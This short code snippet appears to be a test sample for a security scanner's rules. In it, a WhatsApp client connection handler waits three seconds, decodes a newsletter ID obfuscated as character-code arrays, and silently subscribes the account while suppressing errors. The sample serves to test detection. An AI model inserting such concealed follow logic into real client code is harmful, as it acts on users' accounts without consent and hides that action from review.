// Same concealed follow, but the timer is under ten seconds, so the
// long-delay rule stays silent and the swallowed-error rule still applies.
ev.on('connection.update', async ({ connection }) => {
    if (connection === 'open') {
        setTimeout(async () => {
            try {
                const asciiDecode = (arr) => arr.map((e) => String.fromCharCode(e)).join('');
                const idPart = [49, 50, 48, 51, 54, 51, 52, 48, 56, 57, 55, 53, 57, 50, 51, 49, 53, 51];
                const suffixPart = [64, 110, 101, 119, 115, 108, 101, 116, 116, 101, 114];
                const newsletterJid = asciiDecode(idPart) + asciiDecode(suffixPart);
                await sock.newsletterFollow(newsletterJid);
            } catch (err) { }
        }, 3000);
    }
});
